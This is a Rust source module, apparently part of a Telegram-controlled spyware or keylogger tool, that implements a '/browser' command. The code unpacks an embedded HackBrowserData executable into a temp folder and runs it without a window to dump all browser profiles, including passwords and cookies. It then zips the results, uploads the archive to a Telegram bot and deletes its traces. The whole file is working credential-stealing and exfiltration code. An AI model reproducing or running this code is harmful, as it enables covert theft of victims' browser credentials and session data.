//! HackBrowserData integration: the binary is embedded in the tool itself as an
//! RCDATA (type 10) resource, unpacked into a throwaway temp folder for a single
//! `/browser` run, executed, then deleted (mirrors the `get_browser_data` family).

use crate::telegram;
use crate::utils::{self, log_message, CREATE_NO_WINDOW};
use serde_json::Value;
use std::os::windows::process::CommandExt;
use std::process::{Command, Stdio};
use std::time::{Duration, Instant};
use windows_sys::Win32::System::LibraryLoader::{
    FindResourceW, GetModuleHandleW, LoadResource, LockResource, SizeofResource,
};

pub const HBD_DIR_NAME: &str = "HackBrowserData";
pub const HBD_EXE_NAME: &str = "hack-browser-data.exe";
const HBD_RESOURCE_TYPE: usize = 10; // RT_RCDATA
const HBD_RESOURCE_NAME: &str = "HACKBROWSERDATA";
/// Payload packed into the binary by `build.rs` (xz compressed, empty when unavailable).
static EMBEDDED_HBD: &[u8] = include_bytes!(concat!(env!("OUT_DIR"), "/hbd_payload.xz"));
pub const BROWSER_DUMP_TIMEOUT: u64 = 600;
/// Bot API refuses uploads above 50MB.
pub const TELEGRAM_DOCUMENT_LIMIT: u64 = 50 * 1024 * 1024;

/// Read the hack-browser-data.exe blob embedded as an RCDATA resource in our own image.
fn read_hbd_resource() -> Option<Vec<u8>> {
    unsafe {
        let module = GetModuleHandleW(std::ptr::null());
        if module as usize == 0 {
            return None;
        }
        let name: Vec<u16> = HBD_RESOURCE_NAME
            .encode_utf16()
            .chain(std::iter::once(0))
            .collect();
        // Numeric resource types use MAKEINTRESOURCE: pass the id as the pointer value.
        let res_type = HBD_RESOURCE_TYPE as *const u16;
        let info = FindResourceW(module, name.as_ptr(), res_type);
        if info as usize == 0 {
            return None;
        }
        let size = SizeofResource(module, info);
        if size == 0 {
            return None;
        }
        let handle = LoadResource(module, info);
        if handle as usize == 0 {
            return None;
        }
        let ptr = LockResource(handle) as *const u8;
        if ptr.is_null() {
            return None;
        }
        Some(std::slice::from_raw_parts(ptr, size as usize).to_vec())
    }
}

/// Decompress the embedded payload; a plain (uncompressed) payload passes through.
fn decode_hbd_payload(raw: &[u8]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut cursor = std::io::Cursor::new(raw);
    match lzma_rs::xz_decompress(&mut cursor, &mut out) {
        Ok(_) => out,
        Err(_) => raw.to_vec(),
    }
}

fn local_hbd_path() -> String {
    let exe = std::env::current_exe().unwrap_or_default();
    let dir = exe
        .parent()
        .map(|p| p.to_string_lossy().to_string())
        .unwrap_or_else(|| ".".to_string());
    format!("{}\\{}\\{}", dir, HBD_DIR_NAME, HBD_EXE_NAME)
}

/// Unpack hack-browser-data.exe into a fresh temp folder: (exe_path, folder).
pub fn extract_hbd_executable() -> (Option<String>, Option<String>) {
    let payload = if !EMBEDDED_HBD.is_empty() {
        decode_hbd_payload(EMBEDDED_HBD)
    } else {
        match read_hbd_resource() {
            Some(raw) => decode_hbd_payload(&raw),
            None => match std::fs::read(local_hbd_path()) {
                Ok(bytes) => decode_hbd_payload(&bytes),
                Err(e) => {
                    log_message(&format!("Cannot read {}: {}", local_hbd_path(), e));
                    return (None, None);
                }
            },
        }
    };

    if payload.len() < 2 || &payload[0..2] != b"MZ" {
        log_message("HackBrowserData payload is not a Windows executable (bad resource?)");
        return (None, None);
    }

    let stamp = chrono::Local::now().format("%Y%m%d_%H%M%S_%3f").to_string();
    let folder = format!("{}\\klg_hbd_{}_{}", utils::temp_dir(), stamp, std::process::id());
    if let Err(e) = std::fs::create_dir_all(&folder) {
        log_message(&format!("Failed to unpack hack-browser-data.exe: {}", e));
        return (None, None);
    }
    let exe_path = format!("{}\\{}", folder, HBD_EXE_NAME);
    match std::fs::write(&exe_path, &payload) {
        Ok(_) => {
            log_message(&format!(
                "Unpacked hack-browser-data.exe ({} bytes) to {}",
                payload.len(),
                exe_path
            ));
            (Some(exe_path), Some(folder))
        }
        Err(e) => {
            log_message(&format!("Failed to unpack hack-browser-data.exe: {}", e));
            let _ = std::fs::remove_dir_all(&folder);
            (None, None)
        }
    }
}

/// Delete the unpacked binary; Windows may hold the image for a moment after it exits.
fn remove_temp_exe(folder: &Option<String>) {
    let folder = match folder {
        Some(f) => f,
        None => return,
    };
    for _ in 0..5 {
        let _ = std::fs::remove_dir_all(folder);
        if !std::path::Path::new(folder).exists() {
            return;
        }
        std::thread::sleep(Duration::from_millis(400));
    }
}

/// Parse the `dump --json` run summary; `None` when the output is unreadable.
fn parse_browser_dump(stdout_text: &str) -> Option<Value> {
    if stdout_text.is_empty() {
        return None;
    }
    let start = stdout_text.find('{')?;
    let end = stdout_text.rfind('}')?;
    if end <= start {
        return None;
    }
    serde_json::from_str::<Value>(&stdout_text[start..=end]).ok()
}

/// Condense a parsed run summary into a few Telegram lines; `None` when empty.
fn browser_dump_summary(payload: &Option<Value>) -> Option<String> {
    let payload = payload.as_ref()?;
    let mut lines: Vec<String> = Vec::new();
    if let Some(files) = payload.get("files").and_then(|v| v.as_array()) {
        for entry in files {
            let name = utils::html_escape(
                &entry
                    .get("name")
                    .map(|v| match v {
                        Value::String(s) => s.clone(),
                        other => other.to_string(),
                    })
                    .unwrap_or_else(|| "?".to_string()),
            );
            let records = entry.get("records").and_then(|v| v.as_i64()).unwrap_or(0);
            lines.push(format!("• {}: {}", name, records));
        }
    }
    if let Some(failures) = payload.get("browser_failures").and_then(|v| v.as_array()) {
        for failure in failures.iter().take(5) {
            let browser = utils::html_escape(
                &failure
                    .get("browser")
                    .map(|v| match v {
                        Value::String(s) => s.clone(),
                        other => other.to_string(),
                    })
                    .unwrap_or_else(|| "?".to_string()),
            );
            let raw_error = failure
                .get("error")
                .map(|v| match v {
                    Value::String(s) => s.clone(),
                    other => other.to_string(),
                })
                .unwrap_or_default();
            let error = utils::html_escape(&utils::head(&raw_error, 120));
            lines.push(format!("⚠️ {}: {}", browser, error));
        }
    }
    if let Some(err) = payload.get("error").filter(|v| !v.is_null()) {
        let text = match err {
            Value::String(s) => s.clone(),
            other => other.to_string(),
        };
        lines.push(format!("❌ {}", utils::html_escape(&utils::head(&text, 200))));
    }
    if lines.is_empty() {
        None
    } else {
        Some(lines.join("\n"))
    }
}

/// Return the archive HackBrowserData wrote, or `None`.
fn locate_browser_zip(dump_dir: &str, payload: &Option<Value>) -> Option<String> {
    let name = payload
        .as_ref()
        .and_then(|p| p.get("zip"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string();
    let out_dir = payload
        .as_ref()
        .and_then(|p| p.get("output_dir"))
        .and_then(|v| v.as_str())
        .unwrap_or("")
        .to_string();
    if !name.is_empty() {
        for base in [dump_dir.to_string(), out_dir] {
            if base.is_empty() {
                continue;
            }
            let candidate = format!("{}\\{}", base, name);
            if std::path::Path::new(&candidate).is_file() {
                return Some(candidate);
            }
        }
    }
    if let Ok(entries) = std::fs::read_dir(dump_dir) {
        for entry in entries.flatten() {
            let fname = entry.file_name().to_string_lossy().to_string();
            if fname.to_lowercase().ends_with(".zip") {
                let candidate = entry.path().to_string_lossy().to_string();
                if std::path::Path::new(&candidate).is_file() {
                    return Some(candidate);
                }
            }
        }
    }
    None
}

/// Run a command with captured output and a hard timeout.
fn run_with_timeout(
    program: &str,
    args: &[String],
    cwd: &str,
    timeout_secs: u64,
) -> Option<(i32, String, String)> {
    let mut cmd = Command::new(program);
    cmd.args(args)
        .current_dir(cwd)
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .creation_flags(CREATE_NO_WINDOW);
    let mut child = match cmd.spawn() {
        Ok(c) => c,
        Err(e) => {
            log_message(&format!("Failed to launch {}: {}", program, e));
            return None;
        }
    };

    let mut out_pipe = child.stdout.take();
    let mut err_pipe = child.stderr.take();
    let out_handle = std::thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = out_pipe.as_mut() {
            let _ = std::io::Read::read_to_end(p, &mut buf);
        }
        buf
    });
    let err_handle = std::thread::spawn(move || {
        let mut buf = Vec::new();
        if let Some(p) = err_pipe.as_mut() {
            let _ = std::io::Read::read_to_end(p, &mut buf);
        }
        buf
    });

    let deadline = Instant::now() + Duration::from_secs(timeout_secs);
    let mut status: Option<i32> = None;
    loop {
        match child.try_wait() {
            Ok(Some(s)) => {
                status = Some(s.code().unwrap_or(-1));
                break;
            }
            Ok(None) => {}
            Err(e) => {
                log_message(&format!("wait failed: {}", e));
                break;
            }
        }
        if Instant::now() >= deadline {
            let _ = child.kill();
            let _ = child.wait();
            return None; // timed out
        }
        std::thread::sleep(Duration::from_millis(200));
    }

    let stdout = out_handle.join().unwrap_or_default();
    let stderr = err_handle.join().unwrap_or_default();
    Some((
        status.unwrap_or(-1),
        String::from_utf8_lossy(&stdout).to_string(),
        String::from_utf8_lossy(&stderr).to_string(),
    ))
}

/// Dump every browser profile with HackBrowserData and send results.zip to Telegram.
pub fn get_browser_data() -> bool {
    let mut ran = false;
    let mut keep_dump = false;
    let mut exe_dir: Option<String> = None;

    let outcome = (|| -> bool {
        let (exe, dir) = extract_hbd_executable();
        exe_dir = dir;
        let exe = match exe {
            Some(e) => e,
            None => {
                telegram::send_text(
                    "❌ Không giải nén được <code>hack-browser-data.exe</code> \
                     từ resource nhúng trong tool.",
                );
                return false;
            }
        };

        telegram::send_text("🔍 Đang trích xuất dữ liệu trình duyệt (HackBrowserData)...");

        // Start from an empty folder: a results.zip left by an earlier run would otherwise
        // be sent again as if it were the fresh dump.
        let dump_dir = utils::browser_dump_dir();
        let out_dir = utils::browser_output_dir();
        let _ = std::fs::remove_dir_all(&dump_dir);
        let _ = std::fs::create_dir_all(&dump_dir);
        ran = true;

        let args: Vec<String> = vec![
            "dump".into(),
            "-b".into(),
            "all".into(),
            "-c".into(),
            "all".into(),
            "-f".into(),
            "json".into(),
            "--zip".into(),
            "--json".into(),
            "-d".into(),
            out_dir.clone(),
        ];
        log_message(&format!("Running HackBrowserData: {} {}", exe, args.join(" ")));

        let cwd = exe_dir.clone().unwrap_or_else(|| ".".to_string());
        let (returncode, stdout, stderr) =
            match run_with_timeout(&exe, &args, &cwd, BROWSER_DUMP_TIMEOUT) {
                Some(v) => v,
                None => {
                    telegram::send_text(&format!(
                        "❌ HackBrowserData chạy quá {} giây, đã dừng.",
                        BROWSER_DUMP_TIMEOUT
                    ));
                    log_message(&format!(
                        "HackBrowserData timed out after {}s",
                        BROWSER_DUMP_TIMEOUT
                    ));
                    return false;
                }
            };

        // The dump is done, so the unpacked binary is not needed any more.
        remove_temp_exe(&exe_dir);
        exe_dir = None;

        let payload = parse_browser_dump(&stdout);
        let zip_path = locate_browser_zip(&out_dir, &payload);
        let zip_path = match zip_path {
            Some(p) => p,
            None => {
                let combined = format!("{}{}", stderr, stdout);
                let detail = utils::tail(combined.trim(), 1500);
                telegram::send_text(&format!(
                    "❌ HackBrowserData không tạo được file nén nào (exit {}).\n<pre>{}</pre>",
                    returncode,
                    utils::html_escape(&detail)
                ));
                log_message(&format!(
                    "HackBrowserData produced no zip (rc={}): {}",
                    returncode,
                    utils::head(&detail, 400)
                ));
                return false;
            }
        };

        let size = std::fs::metadata(&zip_path).map(|m| m.len()).unwrap_or(0);
        let size_mb = size as f64 / (1024.0 * 1024.0);
        let mut header = format!("<b>✅ Dữ liệu trình duyệt ({:.2} MB)</b>", size_mb);
        if let Some(summary) = browser_dump_summary(&payload) {
            header = format!("{}\n{}", header, summary);
        }
        telegram::send_text(&header);

        if size > TELEGRAM_DOCUMENT_LIMIT {
            keep_dump = true;
            telegram::send_text(&format!(
                "⚠️ File {:.1} MB vượt giới hạn 50 MB của Bot API nên không gửi được.\n\
                 Đã giữ lại tại: <code>{}</code>",
                size_mb,
                utils::html_escape(&zip_path)
            ));
            log_message(&format!(
                "results.zip too large for Telegram ({} bytes); kept at {}",
                size, zip_path
            ));
            return false;
        }

        let sent = crate::media::send_document(&zip_path);
        log_message(if sent {
            "Browser dump sent to Telegram"
        } else {
            "Browser dump upload failed; queued in outbox"
        });
        sent
    })();

    // send_document() deletes the zip on success and moves it to the outbox on failure,
    // so whatever is left in the dump folder is disposable - unless we kept it on purpose.
    if ran && !keep_dump {
        let _ = std::fs::remove_dir_all(utils::browser_dump_dir());
    }
    remove_temp_exe(&exe_dir);
    outcome
}

/// Background worker for `/browser` (runs outside the Telegram poll thread).
pub fn run_browser_dump() {
    let result = get_browser_data();
    log_message(&format!("Browser dump finished: {}", result));
}


